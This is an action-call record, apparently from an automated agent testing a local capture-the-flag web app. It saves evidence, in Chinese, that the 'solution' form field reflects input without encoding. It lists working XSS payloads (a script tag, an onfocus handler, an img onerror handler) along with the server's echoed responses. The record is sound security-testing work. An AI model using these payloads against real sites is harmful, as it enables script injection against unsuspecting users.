# Action Call Record

## Action

- Name: save_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"save_evidence","evidence_content":"主体: http://127.0.0.1:32972/page (Dalgona Challenges, Werkzeug/1.0.1 Python/2.7.18)\n动作: POST /page form solution=\u003cpayload\u003e；对照 solution=baseline123 与 4 个逃逸变体\n观测:\n- baseline: value=\"baseline123\" 正常渲染\n- solution=\"\u003e\u003cscript\u003ealert('XSS')\u003c/script\u003e → 响应原样输出 \u003cinput type=text name=solution placeholder=\"Enter solution...\" value=\"\"\u003e\u003cscript\u003ealert('XSS')\u003c/script\u003e\"\u003e，未做 HTML 编码（HTTP 200, body 942B）\n- solution=\" autofocus onfocus=\"alert('XSS') → value=\"\" autofocus onfocus=\"alert('XSS')\"\u003e 原样输出（944B）\n- solution=\"\u003e\u003cimg src=x onerror=\"alert('XSS')\"\u003e → value=\"\"\u003e\u003cimg src=x onerror=\"alert('XSS')\"\u003e\"\u003e（947B）\n控制含义: solution 参数在双引号 HTML 属性上下文中反射且未编码，可从属性逃逸注入任意标签/事件处理器，构成反射型 XSS。","identifier":"save_xss_reflection_evidence","state_delta":"{\"nodes\":[{\"id\":\"http://127.0.0.1:32972/page\",\"type\":\"service\",\"attributes\":{\"server\":\"Werkzeug/1.0.1 Python/2.7.18\",\"param\":\"solution\",\"context\":\"input value attribute\"}}],\"edges\":[]}"}
```

